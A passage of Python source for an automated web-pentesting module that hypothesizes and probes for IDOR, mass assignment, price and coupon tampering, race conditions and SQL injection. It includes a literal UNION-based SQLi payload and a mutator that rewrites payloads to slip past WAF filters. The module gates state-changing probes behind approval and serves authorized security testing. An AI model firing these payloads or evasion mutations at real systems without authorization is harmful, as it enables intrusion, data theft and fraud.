"""zeroday brain — the hacking layer: how a human pentester actually thinks.

Modules detect. A human pentester *notices*: the odd response, the
one-byte difference, the endpoint that answers when it shouldn't — and
pulls the thread. This module is that layer, sitting above the attack
modules and below the planner:

* **Curiosity** — every response is baselined against its siblings
  (same path template / parent): status flips, length deltas, timing
  deltas, reflections, leaked roles/emails, error pages. Oddities are
  not decoration — each one *feeds* the notebook as a hypothesis with
  a why attached ("that's weird, check why"), never silently skipped.
* **Surface feed** — hypotheses come from the discovered surface, not
  just param/path name regexes: endpoints, POST forms and their fields,
  links/scripts/forms mined from HTML+JS responses, JSON keys in
  bodies, coupon codes and privileged paths the app itself advertises.
  Nothing is fixture-shaped: no hardcoded coupon codes, admin paths,
  or success phrases — codes/paths/markers are discovered from the app
  or generated as labelled probes, and judged differentially.
* **Notebook** — hypotheses live in states: open → confirmed / refuted
  / parked, plus honest terminal states (escalated, duplicate,
  blocked-by-approval) so counts never inflate. Parked threads are
  revisited when the hunt stalls; nothing is ever declared "safe" —
  the final verdict is UNKNOWN with open threads named.
* **Manual exploration** — the brain walks the app like a user
  (GET and POST endpoints, forms included), then tampers like a
  pentester: swap IDs, inject role fields, go negative on price, skip
  workflow steps, reuse coupons — and race limited resources
  concurrently. State-changing pokes (and the race) require approval:
  an approval callback, or an explicit ``allow_state_changing=True``
  opt-in (demo/tests). Default is deny; the race never strips the
  client's rate limit / noise governor / budget.
* **Creative payloads** — when a filter/WAF blocks a probe, the
  Mutator evolves the payload (case, comments, tabs, double-encoding),
  learning which mutation family beats which filter. Lessons persist
  through the knowledge store when one is supplied (in-memory
  fallback otherwise), so the next target starts warm.
* **Deep chaining** — goal-directed capability rules, not one
  hardcoded chain: confirmed capabilities (role leak, data read,
  SQLi, money/logic wins) are scored against the operator's goals
  (admin, rce, data, money, ...) and combined with whatever surface
  exists (register endpoint, privileged path, checkout). Tiny + tiny
  = critical.
* **Judgment** — severity comes from *demonstrated impact*, every
  confirmation requires a differential against a control (identity
  diff for IDOR, extracted-data diff for SQLi — a brace or a version
  number alone proves nothing), and every finding is routed through
  the central validation gate (``zeroday.validation.calibrate``)
  before it counts as confirmed. An LLM, when supplied, may *suggest*
  hypotheses/payloads; suggestions are validated against the known
  surface and judged by the same differentials — fail-closed.

Deterministic core: no LLM required. Everything the brain decides is
visible in the transcript as stage-tagged lines:

    [curiosity] /api/users/2 answered 200 like its siblings but the
                body is a *different* user — that's odd, checking why
    [hypothesis] H4 opened: idor on /api/users/1 (numeric trailing id)
    [poke] H4 → GET /api/users/2 (swap id)
    [judgment] H4 confirmed — other identity's data, absent from
                own/control responses
    [chain] role leak + register endpoint → mass-assignment (admin goal)
    [proof] IMPACT: admin-access via register-role-admin — ...
"""

from __future__ import annotations

import json
import re
import statistics
import threading
import time
import uuid
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from html.parser import HTMLParser
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

from .findings import Evidence, Finding, enforce_quote
from .http_client import HttpClient
from .validation import calibrate as _gate_calibrate

# ---------------------------------------------------------------------------
# Signals: what a human notices
# ---------------------------------------------------------------------------

# Param name → the kind of hypothesis a pentester forms about it.
_PARAM_SIGNALS: list[tuple[re.Pattern, str]] = [
    (re.compile(r"^(id|uid|user_?id|account|acc|doc|file|order_?id)$", re.I),
     "idor"),
    (re.compile(r"(price|amount|total|cost|qty|quantity|discount)", re.I),
     "price-tamper"),
    (re.compile(r"(role|is_?admin|admin|group|priv|level)", re.I),
     "mass-assignment"),
    (re.compile(r"^(q|query|search|keyword|term)$", re.I), "injection"),
    (re.compile(r"(code|coupon|voucher|promo|gift)", re.I), "coupon-abuse"),
    (re.compile(r"(step|flow|stage|state|phase)", re.I), "workflow-skip"),
    (re.compile(r"^(url|next|redirect|return|dest)$", re.I), "redirect"),
]

# Endpoint path → extra hypotheses a human forms just from the name.
_PATH_SIGNALS: list[tuple[re.Pattern, str]] = [
    (re.compile(r"(register|sign-?up|join)", re.I), "mass-assignment"),
    (re.compile(r"(redeem|coupon|voucher)", re.I), "coupon-abuse"),
    (re.compile(r"(checkout|payment|order)", re.I), "price-tamper"),
]

# Body signatures a curious human reacts to.
_LEAK_RE = re.compile(
    r"[\"'](?:role|is_admin|admin)[\"']\s*:\s*[\"']?(?:admin|true)", re.I)
_EMAIL_RE = re.compile(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}")
_SQL_ERROR_RE = re.compile(
    r"(sql|syntax|sqlite|mysql|postgres|ora-\d+|odbc).{0,40}(error|"
    r"exception|near|failed)|OperationalError", re.I | re.S)
_WAF_RE = re.compile(
    r"waf|blocked by rule|request rejected|not acceptable|"
    r"access denied -|mod_security|forbidden by policy", re.I)

# Path shapes discovered from the app itself (never assumed to exist).
_PRIVILEGED_RE = re.compile(
    r"(admin|dashboard|manage|management|panel|console|internal|"
    r"backoffice|superuser)", re.I)
_REGISTER_RE = re.compile(r"(register|sign-?up|join|create-account)", re.I)
_LOGIN_RE = re.compile(r"(login|sign-?in|auth/session)", re.I)

# Demonstrated impact → severity. Judgment: impact is what the server
# DID, never what the payload was called.
_IMPACT_SEVERITY = {
    "admin-access": "critical",
    "data-read": "high",
    "price-manipulation": "high",
    "workflow-skip": "high",
    "race-condition": "high",
    "coupon-reuse": "medium",
    "sqli": "critical",
    "open-redirect": "low",
}

# Honest demonstrated-impact phrasing for finding titles (the central
# validation gate reads titles; name the impact that was proven).
_IMPACT_TITLE = {
    "admin-access": "privilege escalation — admin role granted",
    "data-read": "IDOR — foreign data read",
    "price-manipulation": "price tampering — negative total accepted",
    "workflow-skip": "workflow-skip exploited — final step reached "
                     "without prior steps",
    "race-condition": "race condition — limited resource won repeatedly",
    "coupon-reuse": "coupon tampering — single-use code redeemed twice",
    "sqli": "SQL injection — extracted data differential",
    "open-redirect": "open redirect — external Location honored",
}

# Base notebook priority per hypothesis kind.
_KIND_PRIORITY = {
    "mass-assignment": 90, "sqli": 90, "waf-bypass": 85, "idor": 80,
    "injection": 70, "price-tamper": 60, "workflow-skip": 55,
    "race": 55, "coupon-abuse": 50, "redirect": 20,
}

# Which kinds serve which operator goal (goals actually steer order).
_GOAL_KINDS = {
    "admin": ("mass-assignment", "idor", "sqli", "waf-bypass"),
    "rce": ("injection", "sqli", "waf-bypass"),
    "data": ("idor", "sqli", "injection"),
    "money": ("price-tamper", "coupon-abuse", "race", "workflow-skip"),
    "logic": ("workflow-skip", "price-tamper", "coupon-abuse", "race"),
    "auth": ("mass-assignment", "idor"),
}

# Hypothesis kind → impact it would prove (dedupe / chain bookkeeping).
_KIND_IMPACT = {
    "idor": "data-read", "price-tamper": "price-manipulation",
    "workflow-skip": "workflow-skip", "coupon-abuse": "coupon-reuse",
    "race": "race-condition", "injection": "sqli", "sqli": "sqli",
    "waf-bypass": "sqli", "mass-assignment": "admin-access",
    "redirect": "open-redirect",
}

# Computed SQLi canary: the payload asks the DB to *compute* this; a
# reflected payload cannot contain it contiguously.
_SQLI_CANARY = "ZD1337CANARY"          # 'ZD' || (7*191) || 'CANARY'
_SQLI_PAYLOAD = ("x' UNION SELECT version(),"
                 "'ZD'||(7*191)||'CANARY'-- -")
_VERSION_TOKEN_RE = re.compile(r"\b\d+\.\d+(?:\.\d+)?\b")
_IDENTITY_KEYS = {"id", "user_id", "uid", "account_id", "email",
                  "username", "user_name", "name", "account", "owner"}

_STATIC_EXT = (".css", ".png", ".jpg", ".jpeg", ".gif", ".svg", ".ico",
               ".woff", ".woff2", ".ttf", ".map", ".mp4", ".webp")


@dataclass
class Observation:
    """What the response actually looked like — the curiosity input."""
    url: str
    status: int
    length: int
    elapsed_ms: float
    body: str = ""
    headers: dict = field(default_factory=dict)
    method: str = "GET"


@dataclass
class Oddity:
    kind: str  # status-flip|length-delta|timing-delta|leak|error|reflection|waf
    detail: str          # human phrasing: what is weird and why it matters
    endpoint: str
    param: str = ""
    weight: int = 1


@dataclass
class Hypothesis:
    id: int
    kind: str
    title: str
    endpoint: str
    param: str = ""
    method: str = "GET"
    # open|confirmed|refuted|parked|escalated|duplicate|blocked
    state: str = "open"
    score: int = 50
    note: str = ""       # why it was opened (the curiosity trail)
    meta: dict = field(default_factory=dict)
    tried: list[str] = field(default_factory=list)  # techniques already fired
    visits: int = 0


@dataclass
class Poke:
    """One concrete probe derived from a hypothesis."""
    technique: str
    method: str
    url: str
    body: str | None = None
    headers: dict = field(default_factory=dict)
    marker: re.Pattern | None = None      # candidate-success signal
    anti_marker: re.Pattern | None = None  # presence → blocked (WAF/filter)
    control_url: str | None = None        # differential control request
    control_body: str | None = None       # control body (POST pokes)
    impact: str = ""                      # what success proves
    severity: str = "medium"
    race: bool = False                    # fire concurrently, not once
    state_changing: bool = False          # needs approval to fire
    meta: dict = field(default_factory=dict)


class Notebook:
    """The hypothesis store. Threads are followed, parked, revisited."""

    def __init__(self) -> None:
        self.entries: list[Hypothesis] = []
        self._seq = 0

    def find(self, kind: str, endpoint: str, param: str) -> Hypothesis | None:
        return next((h for h in self.entries
                     if (h.kind, h.endpoint, h.param)
                     == (kind, endpoint, param)), None)

    def open(self, kind: str, title: str, endpoint: str, param: str = "",
             method: str = "GET", note: str = "", meta: dict | None = None,
             score: int | None = None) -> Hypothesis:
        # Dedupe: same kind+endpoint+param is one thread, bumped not cloned.
        existing = self.find(kind, endpoint, param)
        if existing is not None:
            existing.score = min(200, existing.score + 5)
            if note and note not in existing.note:
                existing.note = (existing.note + "; " + note).strip("; ")
            for k, v in (meta or {}).items():
                existing.meta.setdefault(k, v)
            return existing
        self._seq += 1
        h = Hypothesis(id=self._seq, kind=kind, title=title,
                       endpoint=endpoint, param=param, method=method,
                       score=_KIND_PRIORITY.get(kind, 50)
                       if score is None else score,
                       note=note, meta=dict(meta or {}))
        self.entries.append(h)
        return h

    def get(self, hid: int) -> Hypothesis | None:
        return next((h for h in self.entries if h.id == hid), None)

    def next_open(self) -> Hypothesis | None:
        open_ = [h for h in self.entries if h.state == "open"]
        return max(open_, key=lambda h: (h.score, -h.id), default=None)

    def parked(self) -> list[Hypothesis]:
        return [h for h in self.entries if h.state == "parked"]

    def counts(self) -> dict[str, int]:
        out: dict[str, int] = {}
        for h in self.entries:
            out[h.state] = out.get(h.state, 0) + 1
        return out


class Mutator:
    """Evolves payloads against filters/WAFs, learning from each response.

    Mutation families are ordered cheap→exotic; each blocked response
    advances the family. Wins are recorded in the LessonBook so the next
    target with a similar filter starts warm.
    """

    FAMILIES = ("case", "comment", "tab", "double-encode", "newline")

    def mutate(self, payload: str, family: str) -> str:
        if family == "case":
            return "".join(c.upper() if i % 2 else c.lower()
                           for i, c in enumerate(payload))
        if family == "comment":
            return payload.replace(" ", "/**/")
        if family == "tab":
            return payload.replace(" ", "\t")
        if family == "double-encode":
            return payload.replace(" ", "%2520").replace("'", "%2527")
        if family == "newline":
            return payload.replace(" ", "%0a")
        return payload


class LessonBook:
    """What worked, remembered per context (the learning layer).

    Keyed by (kind, context). When a knowledge store is supplied,
    lessons persist via ``record_lesson``/``recall_lessons`` and are
    reloaded on construction; any store failure degrades to the
    in-memory book (learning reorders, never amputates).
    """

    _LESSON_RE = re.compile(
        r"^brain-lesson:(?P<kind>[^|]+)\|(?P<context>[^|]*)\|"
        r"(?P<technique>.+)$")

    def __init__(self, knowledge=None, host: str = "") -> None:
        self.wins: dict[tuple[str, str], dict[str, int]] = {}
        self.knowledge = knowledge
        self.host = host
        self.loaded = 0
        self._load()

    def _load(self) -> None:
        if self.knowledge is None:
            return
        try:
            rows = self.knowledge.recall_lessons(
                host=self.host, stack_sig="brain", limit=100) or []
        except Exception:
            return
        for row in rows:
            m = self._LESSON_RE.match(str(row.get("lesson") or ""))
            if not m:
                continue
            bucket = self.wins.setdefault(
                (m.group("kind"), m.group("context")), {})
            tech = m.group("technique")
            bucket[tech] = bucket.get(tech, 0) + 1
            self.loaded += 1

    def record(self, kind: str, context: str, technique: str) -> None:
        bucket = self.wins.setdefault((kind, context), {})
        bucket[technique] = bucket.get(technique, 0) + 1
        if self.knowledge is not None:
            try:
                self.knowledge.record_lesson(
                    host=self.host, stack_sig="brain",
                    surface=f"{kind}|{context}",
                    lesson=f"brain-lesson:{kind}|{context}|{technique}",
                    outcome="win")
            except Exception:
                pass  # in-memory fallback already recorded

    def rank(self, kind: str, context: str,
             techniques: list[str]) -> list[str]:
        def score(t: str) -> int:
            exact = self.wins.get((kind, context), {}).get(t, 0)
            elsewhere = sum(b.get(t, 0) for (k, _), b in self.wins.items()
                            if k == kind)
            return 2 * exact + elsewhere
        return sorted(techniques,
                      key=lambda t: (-score(t), techniques.index(t)))


@dataclass
class BrainResult:
    findings: list[Finding]
    transcript: list[str]
    verdict: str
    stats: dict


class HackerBrain:
    """The thinking loop: observe → hypothesize → poke → judge → chain.

    ``approval`` is a callback ``(action: dict) -> bool`` consulted
    before every state-changing poke (POST flows, coupon/price/
    workflow tampering, the concurrent race) and before walking POST
    endpoints during exploration. Without a callback, state-changing
    work requires the explicit ``allow_state_changing=True`` opt-in —
    the default is deny. A callback that returns falsy or raises
    denies (fail-closed).
    """

    def __init__(self, client: HttpClient,
                 goals: tuple[str, ...] = ("admin", "rce", "data"),
                 llm=None, knowledge=None,
                 approval=None, allow_state_changing: bool = False,
                 max_cycles: int = 60, max_requests: int = 220,
                 stall_limit: int = 3) -> None:
        self.client = client
        self.goals = tuple(g.lower() for g in goals)
        self.llm = llm              # optional: suggests, never confirms
        self.knowledge = knowledge  # optional: persisted lesson store
        self.approval = approval
        self.allow_state_changing = allow_state_changing
        self.max_cycles = max_cycles
        self.max_requests = max_requests
        self.stall_limit = stall_limit
        self.notebook = Notebook()
        self.mutator = Mutator()
        host = urlsplit(client.base_url).netloc
        self.lessons = LessonBook(knowledge, host=host)
        self.transcript: list[str] = []
        self.findings: list[Finding] = []
        self._observations: list[Observation] = []
        self._surface: list[dict] = []        # normalized inventory
        self._discovered_codes: list[str] = []
        self._capabilities: set[str] = set()  # proven/observed abilities
        self._oddities = 0
        self._extra_requests = 0              # race-clone wire requests
        self._cycle = 0
        self._stall = 0
        self._probe_seq = 0

    # ---------------------------------------------------------- transcript

    def _say(self, stage: str, text: str) -> None:
        self.transcript.append(f"[{stage}] {text}")

    # ------------------------------------------------------------ approval

    def _approve(self, action: dict) -> bool:
        """State-changing gate. Callback decides; else explicit opt-in."""
        if not action.get("state_changing"):
            return True
        if self.approval is not None:
            try:
                return bool(self.approval(action))
            except Exception:
                return False
        return bool(self.allow_state_changing)

    # ------------------------------------------------------------ plumbing

    def _requests_made(self) -> int:
        return len(self.client.transcript) + self._extra_requests

    def _budget_left(self) -> bool:
        return self._requests_made() < self.max_requests

    def _request(self, method: str, url: str, body: str | None = None,
                 headers: dict | None = None) -> Observation | None:
        try:
            started = time.monotonic()
            r = self.client.request(method, url, data=body,
                                    headers=headers)
        except Exception:
            return None
        if r is None:
            return None
        obs = Observation(url=url, status=r.status_code,
                          length=len(r.text or ""),
                          elapsed_ms=(time.monotonic() - started) * 1000,
                          body=r.text or "", headers=dict(r.headers),
                          method=method)
        self._observations.append(obs)
        self._harvest_codes(obs.body)
        return obs

    def _get(self, url: str, headers: dict | None = None) -> Observation | None:
        return self._request("GET", url, headers=headers)

    def _post(self, url: str, body: str,
              headers: dict | None = None) -> Observation | None:
        return self._request("POST", url, body=body, headers=headers)

    def _probe_code(self, label: str = "ZD") -> str:
        """A generated coupon-shaped probe (labelled, not fixture data).

        If the app accepts and re-accepts a code it never issued, that
        is itself the abuse; if it validates codes, the probe is
        refused and nothing is claimed.
        """
        self._probe_seq += 1
        return f"{label}-{uuid.uuid4().hex[:8].upper()}{self._probe_seq}"

    # ------------------------------------------------------------- phase 0

    def hunt(self, surface) -> BrainResult:
        """Walk the app, then think at it until the budget is spent.

        ``surface`` is the discovered inventory: a list of entries
        (dicts with path/url, method, params as list or dict, forms,
        fields) or a dict with ``endpoints``/``forms`` lists. Entries
        discovered from responses (links, scripts, forms) join it.
        """
        entries = _normalize_surface(surface)
        self._say("explore", f"walking the app like a user first — "
                             f"{len(entries)} surface entr"
                             f"{'y' if len(entries) == 1 else 'ies'}"
                             f" (goals: {', '.join(self.goals)})")
        if self.lessons.loaded:
            self._say("learning", f"recalled {self.lessons.loaded} "
                                  f"persisted lesson(s) from the "
                                  f"knowledge store")
        self._explore(entries)
        self._llm_suggest()
        while (self._cycle < self.max_cycles and self._budget_left()):
            self._cycle += 1
            h = self.notebook.next_open()
            if h is None:
                if not self._grit_reopen():
                    break
                continue
            before = self.notebook.counts()
            self._work(h)
            after = self.notebook.counts()
            if after != before:
                self._stall = 0
            else:
                self._stall += 1
                if self._stall >= self.stall_limit:
                    self._grit_reopen()
        verdict = self._verdict()
        confirmed = [f for f in self.findings
                     if f.confidence == "confirmed"]
        leads = [f for f in self.findings if f.confidence != "confirmed"]
        return BrainResult(
            findings=self.findings, transcript=self.transcript,
            verdict=verdict,
            stats={
                "cycles": self._cycle,
                "requests": self._requests_made(),
                "hypotheses": self.notebook.counts(),
                "confirmed_findings": len(confirmed),
                "lead_findings": len(leads),
                "oddities": self._oddities,
                "surface_entries": len(self._surface),
                "discovered_codes": list(self._discovered_codes),
                "capabilities": sorted(self._capabilities),
                "lessons": {f"{k[0]}|{k[1]}": v for k, v
                            in self.lessons.wins.items()},
            })

    def _explore(self, entries: list[dict]) -> None:
        """Walk each endpoint like a user; curiosity watches every answer.

        POST endpoints are walked too (form fields filled with sample
        values) when state-changing work is approved; otherwise they
        are inventoried and hypothesized from, but not fired.
        Endpoints discovered in responses join the walk queue.
        """
        queue = list(entries)
        seen: set[str] = set()
        walked = 0
        while queue and walked < 80:
            if not self._budget_left():
                return
            entry = queue.pop(0)
            path, method = entry["path"], entry["method"]
            params, fields = entry["params"], entry["fields"]
            key = f"{method} {path} {','.join(sorted(params))}"
            if key in seen:
                continue
            if any(e["method"] == method and e["path"] == path
                   and set(params) <= set(e["params"])
                   for e in self._surface):
                continue  # already walked with a superset of params
            seen.add(key)
            if entry not in self._surface:
                self._surface.append(entry)
            walked += 1
            url = self.client.base_url + path
            obs = None
            if method == "GET":
                if params:
                    url = _with_params(url, {p: fields.get(p)
                                             or _sample_value(p)
                                             for p in params})
                obs = self._get(url)
            elif method == "POST":
                action = {"kind": "explore", "method": "POST", "url": url,
                          "state_changing": True,
                          "technique": "walk-post"}
                if self._approve(action):
                    body = urlencode({
                        p: _explore_value(p, fields.get(p))
                        for p in params} or {"zdprobe": "1"})
                    obs = self._post(url, body)
                else:
                    self._say("explore", f"POST {url} inventoried, not "
                                         f"walked — state-changing "
                                         f"approval denied")
            if obs is not None:
                self._say("explore", f"{method} {url} → {obs.status} "
                                     f"({obs.length}b)")
                oddities = self._curious(obs, entry)
                for found in _discover_from_body(
                        obs.body, path,
                        urlsplit(self.client.base_url).netloc):
                    fkey = (f"{found['method']} {found['path']} "
                            f"{','.join(sorted(found['params']))}")
                    if fkey not in seen:
                        queue.append(found)
                self._hypothesize_from(entry, obs, oddities)
            else:
                if method == "GET":
                    self._say("explore", f"{method} {url} (no answer)")
                self._hypothesize_from(entry, None, [])

    # ---------------------------------------------------------- curiosity

    def _siblings(self, obs: Observation) -> list[Observation]:
        """Prior responses from the same template, else same parent."""
        template = _path_template(urlsplit(obs.url).path)
        parent = urlsplit(obs.url).path.rsplit("/", 1)[0] or "/"
        prior = [o for o in self._observations if o is not obs
                 and o.method == obs.method]
        same = [o for o in prior
                if _path_template(urlsplit(o.url).path) == template]
        if len(same) >= 1:
            return same
        return [o for o in prior
                if (urlsplit(o.url).path.rsplit("/", 1)[0] or "/")
                == parent]

    def _curious(self, obs: Observation, entry: dict) -> list[Oddity]:
        """Notice what is odd vs siblings and say why. Oddities feed
        hypotheses (see _hypothesize_from) — they are never discarded."""
        oddities: list[Oddity] = []
        params = entry.get("params") or []
        # --- baseline diffing vs sibling responses -------------------
        sibs = self._siblings(obs)
        if sibs:
            modal_status = statistics.mode([s.status for s in sibs])
            if obs.status != modal_status and \
                    (obs.status < 400) != (modal_status < 400):
                oddities.append(Oddity(
                    "status-flip",
                    f"answered {obs.status} where {len(sibs)} sibling(s) "
                    f"answered {modal_status} — this door behaves "
                    f"differently, check why", obs.url, weight=4))
            med_len = statistics.median([s.length for s in sibs])
            if abs(obs.length - med_len) > max(128, 0.5 * med_len):
                oddities.append(Oddity(
                    "length-delta",
                    f"body is {obs.length}b vs sibling median "
                    f"{med_len:.0f}b — something extra (or missing) "
                    f"is in this response", obs.url, weight=3))
            med_ms = statistics.median([s.elapsed_ms for s in sibs])
            if med_ms > 0 and obs.elapsed_ms > max(500.0, 4 * med_ms):
                oddities.append(Oddity(
                    "timing-delta",
                    f"took {obs.elapsed_ms:.0f}ms vs sibling median "
                    f"{med_ms:.0f}ms — slow paths often mean a query "
                    f"or a sleep is reachable", obs.url, weight=3))
        # --- content signals ------------------------------------------
        if obs.status >= 500:
            oddities.append(Oddity(
                "error", f"HTTP {obs.status} — errors leak internals",
                obs.url, weight=3))
        if _SQL_ERROR_RE.search(obs.body):
            oddities.append(Oddity(
                "error", "SQL error text in the body — input likely "
                         "reaches a query", obs.url, weight=5))
        if _LEAK_RE.search(obs.body):
            oddities.append(Oddity(
                "leak", "body leaks an admin role marker — whose account "
                        "is this, and can I get one?", obs.url, weight=5))
        emails = set(_EMAIL_RE.findall(obs.body))
        if emails:
            oddities.append(Oddity(
                "leak", f"body carries {len(emails)} email identit"
                        f"{'y' if len(emails) == 1 else 'ies'} — personal "
                        f"data in reach", obs.url, weight=3))
        for p in params:
            sample = entry.get("fields", {}).get(p) or _sample_value(p)
            # Only distinctive samples count: "1"/"10"/"x" appear in
            # page furniture and prove no reflection.
            if sample and len(sample) >= 4 and sample in obs.body:
                oddities.append(Oddity(
                    "reflection", f"parameter {p!r} is reflected — the app "
                                  f"evaluates what I send", obs.url, p, 2))
        if _WAF_RE.search(obs.body) and obs.status >= 400:
            oddities.append(Oddity(
                "waf", "a filter answered instead of the app — filters "
                       "have seams", obs.url, weight=4))
        for odd in oddities:
            self._say("curiosity", f"{odd.endpoint}: {odd.detail}")
        self._oddities += len(oddities)
        return oddities

    def _harvest_codes(self, body: str) -> None:
        """Coupon/promo codes the app itself advertises (HTML/JS/JSON)."""
        if not body:
            return
        patterns = (
            r"(?i)(?:coupon|promo|voucher|discount|gift)(?:\s+code)?"
            r"\s*[:=]\s*[\"']?(?!(?:coupon|promo|voucher|code)\b)"
            r"([A-Za-z0-9][A-Za-z0-9_-]{2,24})",
            r"[\"'](?:coupon|promo|voucher|code)[\"']\s*:\s*"
            r"[\"']([A-Za-z0-9][A-Za-z0-9_-]{2,24})[\"']",
        )
        for pat in patterns:
            for code in re.findall(pat, body):
                if code.upper() in ("CODE", "COUPON", "PROMO"):
                    continue
                # Codes carry a digit or shout in caps; ordinary
                # words after a colon are prose, not codes.
                if not (any(c.isdigit() for c in code)
                        or (code.isupper() and len(code) >= 4)):
                    continue
                if code not in self._discovered_codes:
                    self._discovered_codes.append(code)
                    self._say("curiosity", f"app advertises code "
                                           f"{code!r} — noted for "
                                           f"coupon threads")

    # -------------------------------------------------------- hypothesize

    def _goal_boost(self, kind: str) -> int:
        for i, goal in enumerate(self.goals):
            if kind in _GOAL_KINDS.get(goal, ()):
                return max(0, 35 - 10 * i)
        return 0

    def _open(self, kind: str, endpoint: str, param: str, method: str,
              note: str, meta: dict | None = None,
              score_bump: int = 0) -> Hypothesis:
        existing = self.notebook.find(kind, endpoint, param)
        h = self.notebook.open(
            kind, f"{kind} on {endpoint}", endpoint, param, method,
            note=note, meta=meta,
            score=_KIND_PRIORITY.get(kind, 50) + self._goal_boost(kind)
            + score_bump)
        if existing is None:
            self._say("hypothesis", f"H{h.id} opened: {kind} on "
                                    f"{h.endpoint}"
                                    f"{' (' + note + ')' if note else ''}")
        return h

    def _hypothesize_from(self, entry: dict, obs: Observation | None,
                          oddities: list[Oddity]) -> None:
        path, method = entry["path"], entry["method"]
        params, fields = entry["params"], entry["fields"]
        meta = {"params": list(params), "fields": dict(fields)}
        for p in params:
            for sig, kind in _PARAM_SIGNALS:
                if sig.search(p):
                    self._open(kind, path,
                               "" if kind == "coupon-abuse" else p,
                               method, note=f"parameter {p!r} is "
                                            f"{kind}-shaped",
                               meta=dict(meta))
                    break
            else:
                # Value shape is surface too: a numeric value is an
                # object reference whatever the param is called; a URL
                # value is a redirect candidate.
                value = fields.get(p) or ""
                if re.fullmatch(r"\d{1,10}", value or ""):
                    self._open("idor", path, p, method,
                               note=f"parameter {p!r} carries numeric "
                                    f"object reference {value!r}",
                               meta={**meta, "own_value": value})
                elif value.startswith(("http://", "https://", "//")):
                    self._open("redirect", path, p, method,
                               note=f"parameter {p!r} carries a URL "
                                    f"value", meta=dict(meta))
        for sig, kind in _PATH_SIGNALS:
            if sig.search(path):
                self._open(kind, path, "", method,
                           note=f"path {path!r} is {kind}-shaped",
                           meta=dict(meta))
                break
        # Trailing numeric segment → an object reference a human swaps.
        if re.search(r"/\d+/?$", path):
            self._open("idor", path, "id", "GET",
                       note="numeric object id in the path — swap it",
                       meta=dict(meta))
        # JSON keys in the response are surface: role/price/code keys
        # tell the human what the server tracks.
        if obs is not None:
            for key in _json_keys(obs.body):
                for sig, kind in _PARAM_SIGNALS:
                    if sig.search(key):
                        self._open(kind, path,
                                   "" if kind == "coupon-abuse" else key,
                                   method,
                                   note=f"response JSON carries "
                                        f"{key!r} — {kind}-shaped field",
                                   meta=dict(meta))
                        break
        # --- oddities feed hypotheses (curiosity is not decoration) --
        for odd in oddities:
            self._hypothesize_from_oddity(entry, obs, odd, meta)

    def _hypothesize_from_oddity(self, entry: dict,
                                 obs: Observation | None, odd: Oddity,
                                 meta: dict) -> None:
        path, method = entry["path"], entry["method"]
        params = entry["params"]
        bump = odd.weight * 2
        if odd.kind == "error" and obs is not None \
                and _SQL_ERROR_RE.search(obs.body):
            self._open("sqli", path, params[0] if params else "q", method,
                       note=f"curiosity: {odd.detail}", meta=dict(meta),
                       score_bump=bump)
        elif odd.kind == "leak" and obs is not None \
                and _LEAK_RE.search(obs.body):
            self._capabilities.add("role-leak")
            self._open("mass-assignment", path, "role", "POST",
                       note=f"curiosity: {odd.detail}",
                       meta={**meta, "leak_body": obs.body[:400]},
                       score_bump=bump)
            if re.search(r"/\d+/?$", path) or params:
                self._open("idor", path,
                           "id" if re.search(r"/\d+/?$", path)
                           else params[0], "GET",
                           note="curiosity: leaked identity data — "
                                "whose else can I read?",
                           meta=dict(meta), score_bump=bump)
        elif odd.kind == "reflection" and odd.param:
            self._open("injection", path, odd.param, method,
                       note=f"curiosity: {odd.detail}", meta=dict(meta),
                       score_bump=bump)
        elif odd.kind == "waf":
            self._open("waf-bypass", path, params[0] if params else "q",
                       "GET", note=f"curiosity: {odd.detail}",
                       meta={**meta, "filter": (obs.body[:80]
                                                if obs else "")},
                       score_bump=bump)
        elif odd.kind == "status-flip":
            if _PRIVILEGED_RE.search(path):
                self._open("mass-assignment", path, "role", "POST",
                           note=f"curiosity: {odd.detail} (privileged "
                                f"path behaves differently)",
                           meta=dict(meta), score_bump=bump)
            elif re.search(r"/\d+/?$", path):
                self._open("idor", path, "id", "GET",
                           note=f"curiosity: {odd.detail}",
                           meta=dict(meta), score_bump=bump)
        elif odd.kind in ("length-delta", "timing-delta") and params:
            kind = "injection" if odd.kind == "timing-delta" else "idor"
            self._open(kind, path, params[0], method,
                       note=f"curiosity: {odd.detail}", meta=dict(meta),
                       score_bump=bump)

    # ------------------------------------------------------- surface feed

    def _inventory_paths(self) -> set[str]:
        return {e["path"] for e in self._surface}

    def _find_entries(self, pattern: re.Pattern,
                      method: str | None = None) -> list[dict]:
        out = [e for e in self._surface if pattern.search(e["path"])
               and (method is None or e["method"] == method)]
        # Prefer entries with known params/fields (real forms first).
        return sorted(out, key=lambda e: -len(e["params"]))

    def _privileged_paths(self) -> list[str]:
        paths = []
        for e in self._surface:
            if _PRIVILEGED_RE.search(e["path"]) \
                    and e["path"] not in paths:
                paths.append(e["path"])
        return paths

    # ---------------------------------------------------------------- LLM

    def _llm_suggest(self) -> None:
        """Optional LLM suggestions: validated, fail-closed, never proof.

        Only surface shape (paths, param names, goals) leaves the
        process — no bodies, headers, or credentials. A suggestion is
        accepted only if its kind is known and its endpoint is in the
        discovered inventory; it then becomes an ordinary hypothesis
        judged by the same differentials as everything else.
        """
        if self.llm is None:
            return
        inventory = [{"path": e["path"], "method": e["method"],
                      "params": e["params"]} for e in self._surface[:40]]
        prompt = (
            "You are advising an authorized pentest. Given this "
            "discovered surface and goals, suggest up to 5 hypotheses "
            "as a JSON list of {kind, endpoint, param, payload, "
            "rationale}. kind must be one of: idor, price-tamper, "
            "workflow-skip, coupon-abuse, injection, sqli, "
            "mass-assignment, redirect. endpoint must be copied "
            "exactly from the surface.\n"
            f"goals={list(self.goals)} surface={json.dumps(inventory)}")
        try:
            if hasattr(self.llm, "complete"):
                if getattr(self.llm, "enabled", True) is False:
                    return
                text = self.llm.complete(
                    "Reply with JSON only.", prompt, max_tokens=800)
            elif callable(self.llm):
                text = self.llm(prompt)
            else:
                return
        except Exception:
            self._say("llm", "suggestion call failed — continuing "
                             "deterministic (fail-closed)")
            return
        suggestions = _parse_llm_suggestions(text)
        if suggestions is None:
            self._say("llm", "unparseable suggestions — ignored "
                             "(fail-closed)")
            return
        accepted = rejected = 0
        for sug in suggestions[:8]:
            kind = str(sug.get("kind") or "")
            endpoint = str(sug.get("endpoint") or "")
            param = str(sug.get("param") or "")
            payload = str(sug.get("payload") or "")[:200]
            if kind not in _KIND_IMPACT \
                    or endpoint not in self._inventory_paths() \
                    or (param and not re.fullmatch(
